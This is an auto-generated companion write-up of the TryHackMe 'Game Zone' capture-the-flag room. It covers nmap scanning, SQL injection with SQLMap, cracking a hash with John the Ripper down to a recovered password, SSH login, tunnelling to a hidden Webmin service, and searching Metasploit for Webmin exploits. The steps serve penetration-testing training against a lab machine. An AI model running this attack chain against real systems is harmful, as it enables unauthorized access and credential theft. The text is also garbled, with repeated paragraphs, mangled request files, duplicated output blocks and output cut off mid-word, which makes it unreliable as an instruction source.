# Game Zone

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-66CC693CAC0127A7`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Game Zone.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Game%20Zone.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

This room will cover SQLi (exploiting this vulnerability manually and via SQLMap), cracking a users hashed password, using SSH tunnels to reveal a hidden service and using a metasploit payload to gain root privileges. What is the name of the large cartoon avatar holding a sniper on the forum? Reverse Image Search agent 47*

## Concept

This room will cover SQLi (exploiting this vulnerability manually and via SQLMap), cracking a users hashed password, using SSH tunnels to reveal a hidden service and using a metasploit payload to gain root privileges. What is the name of the large cartoon avatar holding a sniper on the forum? Reverse Image Search agent 47*

## Objective

Reproduce the documented solution for Game Zone and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Deploy the vulnerable machine
- Using SQLMap
- Cracking a password with JohnTheRipper
- Exposing services with reverse SSH tunnels

## Tools

nmap, burpsuite, sqlmap, file, hashcat, john

## Phases

### analysis: Deploy the vulnerable machine

This room will cover SQLi (exploiting this vulnerability manually and via SQLMap), cracking a users hashed password, using SSH tunnels to reveal a hidden service and using a metasploit payload to gain root privileges. What is the name of the large cartoon avatar holding a sniper on the forum? Reverse Image Search agent 47*

**Expected:** ┌──(kali㉿kali)-[~/Downloads/hackpark]
└─$ sudo nmap -sC -sV -T4 -A -Pn -sS -n -O {target_ip} 
[sudo] password for kali: 
Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-27 16:51 EDT
Nmap scan report for {target_ip}
Host is up (0.19s latency).
Not shown: 996 closed tcp ports (reset)
PORT     STATE    SERVICE    VERSION
22/tcp   open     ssh        OpenSSH 7.2p2 Ubuntu 4ubuntu2.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 61:ea:89:f1:d4:a7:dc:a5:50:f7:6d:89:c3:af:0b:03 (RSA)
|   256 b3:7d:72:46:1e:d3:41:b6:6a:91:15:16:c9:4a:a5:fa (ECDSA)
|_  256 53:67:09:dc:ff:fb:3a:3e:fb:fe:cf:d8:6d:41:27:ab (ED25519)
80/tcp   open     http       Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Game Zone
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
1217/tcp filtered hpss-ndapi
8290/tcp filtered unknown
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerp

### analysis: Using SQLMap

SQLMap is a popular open-source, automatic SQL injection and database takeover tool. This comes pre-installed on all version of Kali Linux or can be manually downloaded and installed here. There are many different types of SQL injection (boolean/time based, etc..) and SQLMap automates the whole process trying different techniques. We're going to use SQLMap to dump the entire database for GameZone. Using the page we logged into earlier, we're going point SQLMap to the game review search feature.

**Expected:** ┌──(kali㉿kali)-[~]
└─$ cat request.txt 

]>

  
    Tue Sep 27 18:50:31 EDT 2022
    <![CDATA[http://10.1

### analysis: Cracking a password with JohnTheRipper

John the Ripper (JTR) is a fast, free and open-source password cracker. This is also pre-installed on all Kali Linux machines. We will use this program to crack the hash we obtained earlier. JohnTheRipper is 15 years old and other programs such as HashCat are one of several other cracking programs out there. This program works by taking a wordlist, hashing it with the specified algorithm and then comparing it to your hashed password. If both hashed passwords are the same, it means it has found i

**Expected:** ┌──(kali㉿kali)-[~]
└─$ echo 'ab5db915fc9cea6c78df88106c6500c57f2b52901ca6c0c6218f04122c3efd14' > agent.hash 
                                                                                                                 
┌──(kali㉿kali)-[~]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt agent.hash -format=Raw-SHA256 
Using default input encoding: UTF-8
Loaded 1 password hash (Raw-SHA256 [SHA256 128/128 AVX 4x])
Warning: poor OpenMP scalability for this hash type, consider --fork=4
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
videogamer124    (?)     
1g 0:00:00:00 DONE (2022-09-27 19:01) 1.886g/s 5502Kp/s 5502Kc/s 5502KC/s vimivi..veluca
Use the "--show --format=Raw-SHA256" options to display all of the cracked passwords reliably
Session completed. 

┌──(kali㉿kali)-[~]
└─$ ssh agent47@{target_ip}                  
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ED25519 key fingerprint is SHA256:CyJgMM67uFKDbNb

### analysis: Exposing services with reverse SSH tunnels

Reverse SSH port forwarding specifies that the given port on the remote server host is to be forwarded to the given host and port on the local side. L is a local tunnel (YOU  CLIENT). You

Documented artifact:
agent47@gamezone:~$ ss -tulpn
Netid State      Recv-Q Send-Q         Local Address:Port                        Peer Address:Port              
udp   UNCONN     0      0                          *:68                                     *:*                  
udp   UNCONN     0      0                          *:10000                                  *:*                  
tcp   LISTEN     0      128                        *:22                                     *:*                  
tcp   LISTEN     0      80                 127.0.0.1:3306                                   *:*                  
tcp   LISTEN     0      128                        *:10000                                  *:*                  
tcp   LISTEN     0      128                       :::22                                    :::*                  
tcp   LISTEN     0      128                       :::80                                    :::*     

or

agent47@gamezone:~$ netstat -utan
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State      
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN     
tcp        0      0

**Expected:** ┌──(kali㉿kali)-[~]
└─$ nmap -sV -p 10000 127.0.0.1
Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-27 19:08 EDT
Nmap scan report for localhost (127.0.0.1)
Host is up (0.0028s latency).

PORT      STATE SERVICE VERSION
10000/tcp open  http    MiniServ 1.580 (Webmin httpd)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 39.11 seconds
zsh: segmentation fault  nmap -sV -p 10000 127.0.0.1

using

agent47:videogamer124

Webmin version 	1.580

### analysis: Exposing services with reverse SSH tunnels (command 2)

Reverse SSH port forwarding specifies that the given port on the remote server host is to be forwarded to the given host and port on the local side. L is a local tunnel (YOU  CLIENT). You

Documented artifact:
tunnel ssh

──(kali㉿kali)-[~/Downloads/hackpark]
└─$ ssh -L 10000:127.0.0.1:10000 agent47@{target_ip}
agent47@{target_ip}'s password: 
<REDACTED_SECRET> to Ubuntu 16.04.6 LTS (GNU/Linux 4.4.0-159-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

109 packages can be updated.
68 updates are security updates.

Last login: Tue Sep 27 18:03:14 2022 from {target_ip}
agent47@gamezone:~$

http://127.0.0.1:10000/

**Expected:** ┌──(kali㉿kali)-[~]
└─$ nmap -sV -p 10000 127.0.0.1
Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-27 19:08 EDT
Nmap scan report for localhost (127.0.0.1)
Host is up (0.0028s latency).

PORT      STATE SERVICE VERSION
10000/tcp open  http    MiniServ 1.580 (Webmin httpd)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 39.11 seconds
zsh: segmentation fault  nmap -sV -p 10000 127.0.0.1

using

agent47:videogamer124

Webmin version 	1.580

### privilege_escalation: Privilege Escalation with Metasploit

Using the CMS dashboard version, use Metasploit to find a payload to execute against the machine. What is the root flag? The correct payload will also give you root access. Flag located at /root/root.txt <REDACTED_HASH>* [[HackPark]]

**Expected:** ┌──(kali㉿kali)-[~]
└─$ msfconsole -q
msf6 > search webmin

Matching Modules
================

   #  Name                                           Disclosure Date  Rank       Check  Description
   -  ----                                           ---------------  ----       -----  -----------
   0  exploit/unix/webapp/webmin_show_cgi_exec       2012-09-06       excellent  Yes    Webmin /file/show.cgi Remote Command Execution
   1  auxiliary/admin/webmin/file_disclosure         2006-06-30       normal     No     Webmin File Disclosure
   2  exploit/linux/http/webmin_package_updates_rce  2022-07-26       excellent  Yes    Webmin Package Updates RCE
   3  exploit/linux/http/webmin_packageup_rce        2019-05-16       excellent  Yes    Webmin Package Updates Remote Command Execution
   4  exploit/unix/webapp/webmin_upload_exec         2019-01-17       excellent  Yes    Webmin Upload Authenticated RCE
   5  auxiliary/admin/webmin/edit_html_fileaccess    2012-09-06       normal     No     W

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Game Zone.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Game%20Zone.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
